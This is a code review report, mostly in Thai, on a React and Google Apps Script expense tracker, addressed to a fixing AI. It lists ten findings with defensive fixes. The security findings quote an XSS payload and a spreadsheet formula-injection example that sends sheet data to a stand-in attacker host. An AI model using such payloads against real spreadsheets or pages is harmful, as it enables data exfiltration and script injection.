# Code Review Report
Date: 2026-12-27 | Commit: `ca625bd` | Scope: `Expense-Tracker-main` (ทั้งโปรเจคหลังการแก้ไขรอบก่อนใน `report/Code-Review-Report.md`) | Not reviewed: `node_modules/`, `dist/`, `report/UI-Animation-Motion-Plan.md`

## Instructions for the fixing AI
1. Fix in the order listed under "Fix order", one finding at a time.
2. Before editing, confirm the quoted code still exists. Line numbers may have shifted.
3. For `Suspected` findings, verify first. If not real, skip and explain.
4. Make the smallest change that fixes the issue. Do not change public behavior or add dependencies without asking the user.
5. Run the listed verification after each fix. Tick the box only if it passes.
6. At the end, report what was fixed, skipped and why.

## Summary
จากการตรวจสอบโค้ดปัจจุบัน (React 19 + Vite 8 + TypeScript + Tailwind CSS v4 + Google Apps Script) พบว่า `npm run lint` (`tsc --noEmit`) และ `npm run test:run` (5 suites, 41 tests) ผ่านทั้งหมด และโครงสร้าง UI/UX, Dark Mode, i18n และ a11y ทำไว้ได้ดีมาก อย่างไรก็ตาม ยังพบช่องโหว่ความปลอดภัยและบั๊กด้านความถูกต้อง/ความเสถียรหลายจุดที่หลุดรอดจากการแก้ไขรอบก่อน เช่น Stored XSS ในเทมเพลต `standaloneHtml.ts`, ช่องโหว่ Formula Injection ลง Google Sheets, `CircuitBreaker.shouldExecute()` ที่ไม่เคยถูกเรียกใช้, การส่ง POST แบบ `no-cors` ที่ตรวจ error ไม่ได้, และบั๊ก React 19 `StrictMode` ในตัวเปลี่ยนเดือน

- **Critical:** 1
- **High:** 4
- **Medium:** 4
- **Low:** 1

## Fix order
CR-001 → CR-002 → CR-008 → CR-009 → CR-003 → CR-004 → CR-007 → CR-005 → CR-006 → CR-010

*(หมายเหตุความสัมพันธ์: CR-002 และ CR-008 แก้ไฟล์ `src/data/appsScriptCode.ts` ร่วมกัน; CR-002 และ CR-009 แก้ `src/lib/validation.ts` ร่วมกัน; CR-004, CR-007 และ CR-005 แก้ `src/App.tsx` ร่วมกัน ควรทำเรียงตามลำดับเพื่อลด conflict)*

## Findings

### [x] CR-001 — ช่องโหว่ Stored XSS ใน `standaloneHtml.ts` จากการต่อสตริงลง `innerHTML`
- Severity: Critical | Category: Security | Confidence: Confirmed | Effort: S
- Location: `src/lib/standaloneHtml.ts:699-725` (`renderRecentList`), `src/lib/standaloneHtml.ts:843-856` (`renderMonthlyDashboard`), `src/lib/standaloneHtml.ts:896-905` (`renderDonut`)
- Current code:
  ```js
  container.innerHTML = recent.map(tx => {
    ...
    '<div class="font-semibold text-xs sm:text-sm text-slate-900 truncate">' + tx.title + '</div>' +
    ...
    '<span class="text-[11px] px-2 py-0.2 rounded-md bg-slate-100 text-slate-600">' + tx.category + '</span>' +
    ...
    '<button onclick="deleteTransaction(\'' + tx.id + '\')" class="text-slate-400 hover:text-rose-600 p-1 text-xs">✕</button>' +
  ```
- Problem: เทมเพลต HTML เดี่ยว (`STANDALONE_HTML_CONTENT`) ที่แอปแจกให้ผู้ใช้คัดลอก/ดาวน์โหลดไป deploy ใน Google Apps Script (`Index.html`) นำค่า `tx.title`, `tx.category`, `tx.date` และ `tx.id` มาต่อสตริงใส่ `innerHTML` และ `onclick="..."` โดยไม่ escape HTML/JS และฟอร์มในไฟล์เดียวกันก็ไม่ได้ sanitize ข้อมูลก่อนบันทึก
- Impact: หากมีข้อมูลจาก Google Sheets หรือข้อมูลที่ถูกป้อนมี payload เช่น `<img src=x onerror=alert(1)>` ใน `title`, `category` หรือ `id` จะเกิด Stored XSS รัน JavaScript ใดๆ ก็ได้ในบริบทของหน้าเว็บและ `HtmlService` ของผู้ใช้
- Fix:
  1. เพิ่มฟังก์ชัน `escapeHtml(str)` ในสคริปต์ของ `src/lib/standaloneHtml.ts`:
     ```js
     function escapeHtml(value) {
       return String(value ?? '')
         .replace(/&/g, '&amp;')
         .replace(/</g, '&lt;')
         .replace(/>/g, '&gt;')
         .replace(/"/g, '&quot;')
         .replace(/'/g, '&#39;');
     }
     ```
  2. ครอบทุกค่า dynamic (`tx.title`, `tx.category`, `tx.date`, `label`, `tx.id`) ด้วย `escapeHtml(...)` ก่อนแทรกลงใน `innerHTML`
  3. เปลี่ยนปุ่มลบจาก inline `onclick="deleteTransaction('...')" ` เป็น `data-delete-id="..."` ร่วมกับ event delegation บน `#recent-list` แทน เพื่อป้องกัน JS attribute injection
- Verify: เพิ่ม unit test ตรวจ `STANDALONE_HTML_CONTENT` หรือทดสอบเปิดไฟล์ HTML ที่ export แล้วใส่รายการชื่อ `<img src=x onerror="window.__xss=1">` จากนั้นตรวจสอบว่า `window.__xss` เป็น `undefined` และข้อความถูกแสดงเป็นตัวอักษรธรรมดา แล้วรัน `npm run lint` และ `npm run test:run`
- Risk: หากเปลี่ยนปุ่มลบเป็น event delegation ต้องแน่ใจว่าลงทะเบียน listener ครั้งเดียวตอน init เพื่อไม่ให้ลบซ้ำ

---

### [x] CR-002 — ช่องโหว่ Google Sheets Formula Injection ใน `doPost` และ `sanitizeText`
- Severity: High | Category: Security | Confidence: Confirmed | Effort: S
- Location: `src/data/appsScriptCode.ts:154-180` (`doPost`), `src/lib/validation.ts:46-52` (`sanitizeText`)
- Current code:
  ```ts
  // src/lib/validation.ts:46-52
  export function sanitizeText(input: string, maxLength = MAX_TITLE_LENGTH): string {
    if (typeof input !== 'string') return '';
    return input
      .replace(/[<>"'`\u0000-\u001F\u007F]/g, '')
      .trim()
      .slice(0, maxLength);
  }
  ```
  ```js
  // src/data/appsScriptCode.ts:163-174
  sheet.appendRow([
    timestamp,
    date,
    type,
    title,
    amount,
    category,
    wallet,
    id
  ]);
  ```
- Problem: `sanitizeText` ลบเฉพาะอักขระ HTML (`< > " ' \``) แต่ไม่ได้ป้องกันอักขระขึ้นต้นสูตรของสเปรดชีต (`=`, `+`, `-`, `@`, `\t`, `\r`) และ `doPost` ใน `Code.gs` เขียนค่า `title`, `category`, `wallet`, `date` ลงเซลล์ของ Google Sheets โดยตรง
- Impact: ผู้ใช้หรือผู้ไม่หวังดีที่ส่งข้อมูลไปยัง Web App URL สามารถใส่ `title` เช่น `=IMPORTDATA("https://attacker.example/?d="&D2)` หรือ `=HYPERLINK(...)` ทำให้ Google Sheets ประมวลผลเป็นสูตรจริงเมื่อเจ้าของเปิดสเปรดชีต เสี่ยงต่อการรั่วไหลข้อมูลการเงินหรือ phishing
- Fix:
  1. ใน `src/data/appsScriptCode.ts` เพิ่ม helper `escapeSheetFormula(value)` สำหรับป้องกันฝั่งเซิร์ฟเวอร์ (สำคัญที่สุดเพราะกันการยิงตรงเข้า Web App URL ได้ด้วย):
     ```js
     function escapeSheetFormula(value) {
       const str = String(value == null ? '' : value).trim();
       if (/^[=+\-@\t\r]/.test(str)) {
         return "'" + str;
       }
       return str;
     }
     ```
     แล้วครอบ `date`, `type`, `title`, `category`, `wallet`, `id` ด้วย `escapeSheetFormula(...)` ก่อน `sheet.appendRow(...)`
  2. ใน `src/lib/validation.ts` เพิ่มฟังก์ชันหรืออัปเดต `sanitizeText` (หรือเพิ่ม `escapeFormulaValue` ตอนส่งออก/บันทึก) ให้สอดคล้องกับฝั่ง backend โดยระวังไม่ให้กระทบ test เดิมที่คาดหวังค่า `sanitizeText`
- Verify: เพิ่ม unit test ใน `src/__tests__/validation.test.ts` ทดสอบสตริงที่ขึ้นต้นด้วย `=SUM(A1:A2)`, `+1`, `-1`, `@cmd` และรัน `npm run test:run`
- Risk: หากผู้ใช้ตั้งชื่อรายการขึ้นต้นด้วยเครื่องหมาย `-` หรือ `+` ในชีตจะถูกเก็บเป็น plain text (มี leading `'` ซ่อนอยู่ใน Google Sheets) ซึ่งแสดงผลเหมือนเดิมแต่จะไม่ถูกตีความเป็นสูตร

---

### [x] CR-003 — `CircuitBreaker.shouldExecute()` ไม่เคยถูกเรียกใช้ใน `fetchTransactionsFromSheets()`
- Severity: High | Category: Reliability | Confidence: Confirmed | Effort: S
- Location: `src/lib/fetchTransactionsFromSheets.ts:156-265` (`fetchTransactionsFromSheets`)
- Current code:
  ```ts
  if (!targetUrl) {
    return {
      success: false,
      error: 'Google Sheets Web App URL is empty.',
    };
  }
  // ไม่มี defaultCircuitBreaker.shouldExecute() ก่อนเข้าลูป for (let attempt = 0; attempt <= maxRetries; attempt++)
  ```
- Problem: คลาส `CircuitBreaker` มีเมธอด `shouldExecute()` และมีการเรียก `defaultCircuitBreaker.recordResult(true/false)` ที่บรรทัด 215 และ 254 แต่ฟังก์ชัน `fetchTransactionsFromSheets()` ไม่เคยเรียก `defaultCircuitBreaker.shouldExecute()` ก่อนเริ่มยิงคำขอ
- Impact: แม้จะล้มเหลวครบ 5 ครั้งจน circuit breaker เปลี่ยนสถานะเป็น `'open'` แล้ว การเรียกซิงค์ครั้งถัดไปก็ยังคงยิง `fetch` เต็มจำนวน (`maxRetries + 1` = 4 รอบพร้อม backoff สูงสุดหลายวินาที) ทำให้ circuit breaker ที่เขียนไว้ไม่ทำงานจริง
- Fix: ตรวจสอบ `defaultCircuitBreaker.shouldExecute()` ก่อนเข้าลูป retry (และสามารถเปิด option `bypassCircuitBreaker?: boolean` หากจำเป็น):
  ```ts
  if (!defaultCircuitBreaker.shouldExecute()) {
    return {
      success: false,
      error: 'Circuit breaker is open. Please retry shortly.',
    };
  }
  ```
  หมายเหตุ: ในกรณีที่ผู้ใช้เรียก `fetchTransactionsFromSheets` ด้วย `customConfig.failureThreshold` หรือ `resetTimeoutMs` ที่ต่างจาก default ควรระวังว่า `defaultCircuitBreaker` ใช้ `SHEETS_CONFIG` คงที่ (หรือตรวจให้ชัดใน test ด้วย `resetCircuitBreaker()`)
- Verify: เพิ่ม test ใน `src/__tests__/fetchTransactionsFromSheets.test.ts` ที่ทำให้ล้มเหลวครบ `SHEETS_CONFIG.failureThreshold` (5 ครั้ง) แล้วเรียก `fetchTransactionsFromSheets` ครั้งที่ 6 โดยยืนยันว่า `fetchMock` ไม่ถูกเรียกเพิ่มและได้ `success: false` ทันที จากนั้นรัน `npm run test:run`
- Risk: Test เดิมใน `fetchTransactionsFromSheets.test.ts` มี `beforeEach(() => resetCircuitBreaker())` อยู่แล้ว จึงไม่กระทบ test เดิม

---

### [x] CR-004 — POST บันทึก/ลบรายการใช้ `mode: 'no-cors'` และไม่มี timeout ทำให้ตรวจ error ไม่ได้และข้อมูลหายเงียบๆ
- Severity: High | Category: Correctness | Confidence: Confirmed | Effort: M
- Location: `src/App.tsx:263-294` (`handleAddTransaction`), `src/App.tsx:302-327` (`handleDeleteTransaction`)
- Current code:
  ```ts
  if (webAppUrl.trim()) {
    try {
      await fetch(webAppUrl, {
        method: 'POST',
        mode: 'no-cors', // standard Google Apps Script Web App redirect pattern
        headers: {
          'Content-Type': 'text/plain;charset=utf-8',
        },
        body: JSON.stringify(newTx),
      });

      dispatch({ type: 'CONFIRM_ADD', payload: { id: newId } });
      addToast('success', t('toasts.savedSynced', { title: newTx.title }));
      scheduleResync(webAppUrl);
    } catch (err: unknown) {
      dispatch({ type: 'ROLLBACK_ADD', payload: { id: newId } });
  ```
- Problem:
  1. `mode: 'no-cors'` คืนค่า opaque response (`status: 0`, `ok: false`) และ **ไม่ throw error** แม้เซิร์ฟเวอร์ตอบ HTTP 404/500 หรือ Google Apps Script คืน `{ success: false }` ส่งผลให้แอป dispatch `CONFIRM_ADD`/`CONFIRM_DELETE` และแสดง Toast สีเขียวว่าบันทึกสำเร็จ จากนั้นอีก 2 วินาที `scheduleResync` จะดึงข้อมูลจาก Sheets มาเขียนทับจนรายการที่ผู้ใช้คิดว่าระบบบันทึกแล้วหายไปเฉยๆ
  2. ไม่มี `AbortController` timeout ทำให้หากเครือข่ายค้าง `isSaving` จะค้างเป็น `true` ตลอดไปและล็อกปุ่มบันทึก
- Impact: ผู้ใช้สูญเสียรายการที่เพิ่งกรอกโดยไม่รู้ตัวเมื่อ Apps Script มีปัญหา/URL ผิด/สิทธิ์ไม่ถูกต้อง หรือปุ่มบันทึกค้างจนต้องรีเฟรชหน้า
- Fix:
  1. สร้าง helper `postToSheets(url, body, timeoutMs = 10_000)` ใน `src/lib/fetchTransactionsFromSheets.ts` โดยใช้ `mode: 'cors'` (Google Apps Script Web App รองรับ CORS กับ `Content-Type: text/plain;charset=utf-8` โดยไม่ติด preflight OPTIONS อยู่แล้ว เช่นเดียวกับ `GET` ใน `fetchTransactionsFromSheets.ts` และ `handleTestConnection` ใน `GoogleSheetsModal.tsx`) พร้อม `AbortController` timeout, ตรวจ `res.ok` และตรวจ `data.success !== false`
  2. เรียกใช้ `postToSheets` ใน `handleAddTransaction` และ `handleDeleteTransaction` เพื่อให้เมื่อเกิด HTTP 4xx/5xx, timeout หรือ `{ success: false }` จะเข้า `catch` และเรียก `ROLLBACK_ADD`/`ROLLBACK_DELETE` พร้อมแจ้ง error ได้จริง
- Verify: เขียน unit test สำหรับ `postToSheets` (HTTP 500, `{ success: false }`, timeout, และ success) และทดสอบ integration ใน `App.test.tsx` เมื่อ POST ล้มเหลวว่ารายการถูก rollback และแสดง toast error แล้วรัน `npm run lint` และ `npm run test:run`
- Risk: หากผู้ใช้บางราย deploy Apps Script แบบเก่าที่ไม่ได้ตั้งสิทธิ์ `Who has access: Anyone` คำขอ CORS จะติด redirect ไปหน้า login ของ Google และ throw CORS error — ซึ่งถือเป็นพฤติกรรมที่ถูกต้องกว่าเดิมเพราะผู้ใช้จะได้รับแจ้งเตือนว่าซิงค์ไม่สำเร็จแทนที่ข้อมูลจะหายเงียบๆ

---

### [x] CR-005 — Undo/Redo ไม่ซิงค์กับ Google Sheets และ `ROLLBACK_ADD`/`ROLLBACK_DELETE` ทิ้งประวัติค้างใน `past`
- Severity: High | Category: Correctness | Confidence: Confirmed | Effort: M
- Location: `src/App.tsx:104-116` (`handleUndo`, `handleRedo`), `src/lib/transactionsReducer.ts:154-163` (`ROLLBACK_ADD`), `src/lib/transactionsReducer.ts:199-227` (`ROLLBACK_DELETE`)
- Current code:
  ```ts
  // src/App.tsx:104-116
  const handleUndo = useCallback(() => {
    if (!undoAvailable) return;
    dispatch({ type: 'UNDO' });
    addToast('info', t('toasts.undone'));
  }, [undoAvailable, addToast, t]);
  ```
  ```ts
  // src/lib/transactionsReducer.ts:154-163
  case 'ROLLBACK_ADD': {
    const { id } = action.payload;
    const { [id]: _removed, ...remainingPendingAdds } = state.pendingAdds;

    return {
      ...state,
      present: state.present.filter((tx) => tx.id !== id),
      pendingAdds: remainingPendingAdds,
    };
  }
  ```
- Problem:
  1. `OPTIMISTIC_ADD` และ `OPTIMISTIC_DELETE` ดัน snapshot เดิมเข้า `state.past` แต่เมื่อ POST ล้มเหลวแล้วเรียก `ROLLBACK_ADD` หรือ `ROLLBACK_DELETE` ไม่ได้นำ snapshot นั้นออกจาก `state.past` ทำให้ `canUndo` ยังเป็น `true` และเมื่อกด Undo จะได้ state ซ้ำเดิม (no-op)
  2. เมื่อเชื่อมต่อ Google Sheets (`webAppUrl` ไม่ว่าง) การกด `Ctrl+Z` / `Ctrl+Y` แก้เฉพาะ state ในเครื่อง ไม่ได้ส่งคำสั่งลบ/เพิ่มย้อนกลับไปยัง Google Sheets หากมี `scheduleResync` (2 วินาที) ค้างอยู่ หรือผู้ใช้กด Refresh ภายหลัง การ Undo/Redo จะถูกเขียนทับกลับทันที
- Impact: ผู้ใช้ที่กด Undo หลังเพิ่มหรือลบรายการขณะเชื่อมต่อ Google Sheets จะเห็นรายการเด้งกลับมา/หายไปอีกครั้งใน 2 วินาที และ history stack เสียเมื่อเกิด network rollback
- Fix:
  1. ใน `transactionsReducer.ts`: เก็บ metadata ของการเปลี่ยนแปลง (หรือเปรียบเทียบ `past[past.length - 1]` กับ `present` หลัง rollback) เพื่อ pop snapshot ที่ซ้ำออกใน `ROLLBACK_ADD` และ `ROLLBACK_DELETE`
  2. ใน `App.tsx`: เมื่อ `handleUndo` / `handleRedo` ทำงานและมี `webAppUrl` ให้คำนวณ diff ระหว่าง `present` ก่อนและหลัง Undo/Redo (รายการที่ถูกนำออก → ส่ง `action: 'delete'`, รายการที่ถูกนำกลับ → ส่งเพิ่มรายการ) และยกเลิก `resyncTimerRef` เดิมก่อนส่งคำสั่งซิงค์ใหม่ (หรือปิด Undo/Redo เมื่อโหมด remote sync ไม่รองรับ — ดูหัวข้อ Questions for the user)
- Verify: เพิ่ม unit test ใน `src/__tests__/transactionsReducer.test.ts` ยืนยันว่า `canUndo(rolledBack)` เป็น `false` หลัง `OPTIMISTIC_ADD` → `ROLLBACK_ADD` และ `OPTIMISTIC_DELETE` → `ROLLBACK_DELETE` และทดสอบ `handleUndo` ใน `App.test.tsx` เมื่อมี `webAppUrl` แล้วรัน `npm run test:run`
- Risk: การส่ง POST อัตโนมัติตอน Undo/Redo อาจทำให้ลำดับแถวใน Google Sheets เปลี่ยนไปจากเดิม (รายการที่ถูก undo จากการลบจะถูก append ต่อท้ายชีต) แต่ข้อมูลรวมและ ID ยังตรงกัน

---

### [x] CR-006 — เรียก `setSelectedYear` ใน updater ของ `setSelectedMonth` ทำให้ปีกระโดดทีละ 2 ปีใน React 19 `StrictMode`
- Severity: Medium | Category: Correctness | Confidence: Confirmed | Effort: S
- Location: `src/components/MonthlyDashboardTab.tsx:66-86` (`handlePrevMonth`, `handleNextMonth`)
- Current code:
  ```tsx
  const handlePrevMonth = useCallback(() => {
    setSelectedMonth((prev) => {
      if (prev === 1) {
        setSelectedYear((y) => y - 1);
        return 12;
      }
      return prev - 1;
    });
  }, []);

  const handleNextMonth = useCallback(() => {
    setSelectedMonth((prev) => {
      if (prev === 12) {
        setSelectedYear((y) => y + 1);
        return 1;
      }
      return prev + 1;
    });
  }, []);
  ```
- Problem: `src/main.tsx` ห่อ `<App />` ด้วย `<StrictMode>` ซึ่งใน React 19 (development mode) จะเรียก state updater function ซ้ำ 2 รอบเพื่อตรวจหา side effect การเรียก `setSelectedYear` ภายใน updater ของ `setSelectedMonth` เป็น side effect ที่ทำให้ `setSelectedYear` ถูกเรียก 2 ครั้ง ส่งผลให้ปีเปลี่ยนทีละ ±2 ปีแทนที่จะเป็น ±1 ปีเมื่อกดเลื่อนข้ามเดือน ม.ค. ↔ ธ.ค.
- Impact: ผู้ใช้/นักพัฒนาที่เลื่อนเดือนข้ามปีใน Monthly Dashboard จะข้ามปีไป 1 ปีเต็มโดยไม่รู้ตัว
- Fix: รวม state `selectedMonth` และ `selectedYear` เป็น object เดียว เช่น `const [{ month: selectedMonth, year: selectedYear }, setPeriod] = useState(...)` แล้วอัปเดตทั้งเดือนและปีแบบ pure ใน `setPeriod` ครั้งเดียว:
  ```tsx
  const handlePrevMonth = useCallback(() => {
    setPeriod((prev) =>
      prev.month === 1
        ? { month: 12, year: prev.year - 1 }
        : { month: prev.month - 1, year: prev.year }
    );
  }, []);
  ```
- Verify: เพิ่ม test ใน `src/__tests__/App.test.tsx` (หรือสร้าง `MonthlyDashboardTab.test.tsx`) ห่อด้วย `<StrictMode>` แล้วกดปุ่มเดือนก่อนหน้าจากเดือนมกราคม ยืนยันว่าเปลี่ยนเป็นธันวาคมของปีก่อนหน้าเพียง 1 ปี และรัน `npm run test:run`
- Risk: ต่ำมาก เป็นการ refactor ภายใน `MonthlyDashboardTab` เท่านั้น

---

### [x] CR-007 — Race condition ใน `syncTransactionsFromSheets` และโอกาส ID ชนจาก `'tx-' + Date.now()`
- Severity: Medium | Category: Correctness | Confidence: Confirmed | Effort: S
- Location: `src/App.tsx:150-204` (`syncTransactionsFromSheets`), `src/App.tsx:252` (`handleAddTransaction`)
- Current code:
  ```ts
  // src/App.tsx:150-204
  const syncTransactionsFromSheets = useCallback(
    async (targetUrl: string, showNotification = false, foreground = false): Promise<boolean> => {
      ...
      setIsSyncing(true);
      if (foreground) setIsForegroundSync(true);
      try {
        const getUrl = buildGetTransactionsUrl(url);
        const result = await fetchSheetsWithRetry(getUrl);
        if (result.success && Array.isArray(result.data)) {
          dispatch({ type: 'SET_TRANSACTIONS', payload: result.data });
          ...
      } finally {
        setIsSyncing(false);
        setIsForegroundSync(false);
      }
    },
    [addToast, t]
  );
  ```
  ```ts
  // src/App.tsx:252
  const newId = 'tx-' + Date.now();
  ```
- Problem:
  1. หากมี `syncTransactionsFromSheets` รันซ้อนกัน 2 ตัว (เช่น background `scheduleResync` กับการกด Manual Refresh หรือการเปลี่ยน Web App URL) คำขอเก่าที่ตอบกลับช้ากว่าจะเขียนทับ state ของคำขอใหม่ และ `finally` ของคำขอแรกที่จบก่อนจะรีเซ็ต `isSyncing` เป็น `false` ทั้งที่คำขอที่สองยังโหลดอยู่
  2. `newId = 'tx-' + Date.now()` มีความละเอียดเพียงมิลลิวินาที หากเกิดการสร้างรายการ 2 รายการในมิลลิวินาทีเดียวกัน `OPTIMISTIC_ADD` (`state.present.filter(tx => tx.id !== action.payload.id)`) จะเขียนทับรายการแรกหายไป
- Impact: ข้อมูลที่แสดงอาจย้อนกลับเป็นข้อมูลเก่าหรือมาจาก URL เก่า และรายการที่สร้างเร็วมากอาจชน ID กัน
- Fix:
  1. ใช้ `syncRequestIdRef = useRef(0)` เพิ่มค่าทุกครั้งที่เริ่ม `syncTransactionsFromSheets` และตรวจ `if (requestId !== syncRequestIdRef.current) return false;` ก่อน `dispatch` และก่อน `setIsSyncing(false)` ใน `finally`
  2. เปลี่ยนการสร้าง ID เป็น `typeof crypto !== 'undefined' && typeof crypto.randomUUID === 'function' ? 'tx-' + crypto.randomUUID() : 'tx-' + Date.now() + '-' + Math.random().toString(36).slice(2, 8)`
- Verify: รัน `npm run lint` และ `npm run test:run` พร้อมเพิ่ม test จำลองการเรียก `syncTransactionsFromSheets` ซ้อนกันโดยให้คำขอแรก resolve ช้ากว่าคำขอที่สอง แล้วยืนยันว่า state คงเป็นผลลัพธ์ของคำขอที่สอง
- Risk: รูปแบบ ID เปลี่ยนจาก `tx-<timestamp>` เป็น `tx-<uuid>` ซึ่งยังเป็น string และผ่าน regex filter ใน `loadStoredTransactions()` และ `isValidTransaction()` ตามปกติ

---

### [x] CR-008 — `Code.gs` ขาด `LockService`, ขาด server-side validation และ `new Date(row[0]).toISOString()` อาจพังทั้ง API
- Severity: Medium | Category: Security | Confidence: Confirmed | Effort: M
- Location: `src/data/appsScriptCode.ts:84-105` (`handleApiGet`), `src/data/appsScriptCode.ts:118-193` (`doPost`)
- Current code:
  ```js
  // src/data/appsScriptCode.ts:96
  createdAt: row[0] ? new Date(row[0]).toISOString() : ''
  ```
  ```js
  // src/data/appsScriptCode.ts:132-145
  if (data.action === 'delete' && data.id) {
    const rows = sheet.getDataRange().getValues();
    let deleted = false;
    for (let i = rows.length - 1; i >= 1; i--) {
      if (String(rows[i][7]) === String(data.id)) {
        sheet.deleteRow(i + 1);
        deleted = true;
        break;
      }
    }
  ```
- Problem:
  1. `new Date(row[0]).toISOString()` จะ throw `RangeError: Invalid time value` หากเซลล์ Timestamp (`row[0]`) ในแถวใดแถวหนึ่งถูกแก้เป็นข้อความที่ไม่ใช่วันที่ ทำให้ `GET ?action=getTransactions` พังทั้งชุด (HTTP 500 logic error)
  2. `doPost` ไม่ได้ใช้ `LockService.getScriptLock()` เมื่อมีคำขอ `delete` หรือ `appendRow` พร้อมกัน 2 คำขอ ลำดับแถว (`i + 1`) อาจเลื่อนและลบผิดแถวได้
  3. `doPost` ไม่ได้ตรวจสอบความถูกต้องของข้อมูลฝั่งเซิร์ฟเวอร์ (เช่น `amount <= 0`, `title` ยาวเกิน 200 ตัวอักษร, `type` ไม่ใช่ `income`/`expense`) และ Web App ที่ตั้งสิทธิ์ `Who has access: Anyone` ไม่มีแม้แต่ optional secret token
- Impact: แถวเสียเพียง 1 แถวทำให้แอปดึงข้อมูลไม่ได้ทั้งชีต, การลบพร้อมกันเสี่ยงลบข้อมูลผิดแถว และใครก็ตามที่รู้ URL สามารถอ่าน/เขียน/ลบข้อมูลได้ไม่จำกัด
- Fix:
  1. แปลง `row[0]` อย่างปลอดภัย: ตรวจ `const d = new Date(row[0]); const createdAt = !isNaN(d.getTime()) ? d.toISOString() : '';`
  2. ครอบส่วนเขียน/ลบใน `doPost` ด้วย `const lock = LockService.getScriptLock(); lock.waitLock(10000); try { ... } finally { lock.releaseLock(); }`
  3. เพิ่ม server-side validation ใน `doPost` (ตรวจ `amount > 0 && amount <= 100000000`, `type === 'income' || type === 'expense'`, จำกัดความยาว `title <= 200`)
  4. (ทางเลือก — ถามผู้ใช้ก่อนบังคับใช้) เพิ่ม optional `API_TOKEN` ผ่าน `PropertiesService.getScriptProperties()` ใน `Code.gs`
- Verify: ตรวจสอบ syntax ของ `GOOGLE_APPS_SCRIPT_CODE` และรัน `npm run lint` + `npm run test:run` (หากแยกฟังก์ชัน pure ออกมาหรือทดสอบด้วย `new Function` ใน test จะยิ่งมั่นใจ)
- Risk: ผู้ใช้ที่เคย deploy `Code.gs` ไปแล้วต้องคัดลอกโค้ดใหม่ไป re-deploy บน Google Apps Script เพื่อให้ได้การป้องกันนี้

---

### [x] CR-009 — `isValidTransaction` ไม่ตรวจรูปแบบวันที่และค่า `wallet` ที่รองรับ ทำให้ยอดรวม Dashboard ไม่ตรงกับยอดกระเป๋า
- Severity: Medium | Category: Correctness | Confidence: Confirmed | Effort: S
- Location: `src/lib/validation.ts:154-173` (`isValidTransaction`)
- Current code:
  ```ts
  export function isValidTransaction(item: unknown): item is Transaction {
    if (!item || typeof item !== 'object') return false;
    const tx = item as Record<string, unknown>;
    return (
      typeof tx.id === 'string' &&
      tx.id.trim().length > 0 &&
      typeof tx.date === 'string' &&
      tx.date.trim().length > 0 &&
      (tx.type === 'income' || tx.type === 'expense') &&
      typeof tx.title === 'string' &&
      tx.title.trim().length > 0 &&
      typeof tx.amount === 'number' &&
      Number.isFinite(tx.amount) &&
      tx.amount >= 0 &&
      typeof tx.category === 'string' &&
      typeof tx.wallet === 'string'
    );
  }
  ```
- Problem: `isValidTransaction` ใช้ `tx.date.trim().length > 0` แทน `isValidDateString(tx.date)` และใช้ `typeof tx.wallet === 'string'` แทนการตรวจว่าอยู่ใน `VALID_WALLETS`
- Impact: หากข้อมูลจาก Google Sheets หรือ `localStorage` มีวันที่ผิดรูปแบบ (เช่น `"27/12/2026"`) จะผ่าน guard เข้ามาทำให้ `new Date(b.date).getTime()` เป็น `NaN` และทำลายลำดับการเรียงใน `recentTransactions` ส่วนกรณี `wallet` พิมพ์ผิด (เช่น `"KBank"` หรือมีช่องว่างท้าย `"SCB "`) จะถูกบวกรวมใน `totalIncome`/`totalExpense` ของ Dashboard แต่ไม่ถูกนับใน `walletSummary`/`byWallet` ทำให้ผลรวม 4 กระเป๋าไม่เท่ากับยอดรวมทั้งหมด
- Fix: อัปเดต `isValidTransaction` ให้ใช้ `isValidDateString(tx.date)` และ `VALID_WALLETS.includes(tx.wallet as WalletType)` (และใน `appsScriptCode.ts` ควร `.trim()` ค่า `wallet` และ `category` ตอนอ่านจากชีตด้วย)
- Verify: เพิ่ม test ใน `src/__tests__/validation.test.ts` ทดสอบ `isValidTransaction` กับ `date: '27/12/2026'`, `date: '2026-02-30'`, และ `wallet: 'UNKNOWN'` แล้วยืนยันว่าคืนค่า `false` จากนั้นรัน `npm run test:run`
- Risk: หากผู้ใช้แก้ไข Google Sheets ด้วยมือแล้วพิมพ์ชื่อกระเป๋าตังไม่ตรง 4 ค่า (`SCB`, `K+`, `BAAC`, `เงินสด`) แถวนั้นจะถูกกรองออกแทนที่จะแสดงผิดพลาด — หากต้องการให้เก็บไว้เป็น `'เงินสด'` แทนการตัดทิ้ง ให้ normalize ใน `extractTransactions` ก่อนส่งเข้า reducer

---

### [x] CR-010 — `tsconfig.json` ไม่เปิด `"strict": true` และ `GoogleSheetsModal` ขาด timeout / `trim()` URL
- Severity: Low | Category: Maintainability | Confidence: Confirmed | Effort: S
- Location: `tsconfig.json:1-27`, `src/components/GoogleSheetsModal.tsx:157-205` (`handleTestConnection`)
- Current code:
  ```ts
  // src/components/GoogleSheetsModal.tsx:171-180
  try {
    const pingUrl = inputUrl.includes('?')
      ? `${inputUrl}&action=ping`
      : `${inputUrl}?action=ping`;

    const res = await fetch(pingUrl, {
      method: 'GET',
      mode: 'cors',
    });
  ```
- Problem:
  1. `tsconfig.json` ไม่ได้เปิด `"strict": true` (จึงปิด `strictNullChecks`, `noImplicitAny` ฯลฯ อยู่) ทำให้ `npm run lint` (`tsc --noEmit`) พลาดบั๊กเกี่ยวกับ `null`/`undefined` ได้ง่าย
  2. `handleTestConnection` ใน `GoogleSheetsModal.tsx` ใช้ `inputUrl` โดยไม่ `.trim()` ก่อนต่อ `?action=ping` (ถ้าผู้ใช้เผลอวาง URL ที่มีช่องว่างท้ายจะได้ URL ผิดรูปแบบ) และไม่มี `AbortController` timeout ทำให้ปุ่ม "ทดสอบการเชื่อมต่อ" ค้างได้หากปลายทางไม่ตอบสนอง
- Impact: Type safety ต่ำกว่าที่คาดไว้ และปุ่มทดสอบการเชื่อมต่ออาจค้างไม่รู้จบเมื่อเน็ตช้าหรือ URL ผิด
- Fix:
  1. ใน `GoogleSheetsModal.tsx`: ใช้ `const trimmedUrl = inputUrl.trim();` และเพิ่ม `AbortController` timeout (10 วินาที) พร้อม `clearTimeout` ใน `finally`
  2. เปิด `"strict": true` ใน `tsconfig.json` แล้วแก้ type error ที่โผล่ขึ้นมา (ถ้ามี)
- Verify: รัน `npm run lint`, `npm run test:run`, และ `npm run build` ให้ผ่านทั้งหมดโดยไม่มี error
- Risk: การเปิด `"strict": true` อาจพบ type error เล็กน้อยในไฟล์เดิมที่ต้องตามแก้ให้ครบในครั้งเดียวกัน

## Questions for the user
